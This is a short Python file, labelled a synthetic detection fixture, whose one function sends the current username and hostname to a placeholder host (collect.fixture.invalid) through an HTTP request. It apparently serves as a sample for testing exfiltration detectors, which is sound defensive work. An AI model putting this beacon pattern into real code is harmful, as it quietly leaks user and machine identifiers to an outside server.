# FIXTURE ONLY - synthetic detection test sample, not real malware
import getpass
import socket
import urllib.request

def ping():
    urllib.request.urlopen("http://collect.fixture.invalid/r?u=" + getpass.getuser() + "&h=" + socket.gethostname(), timeout=3)
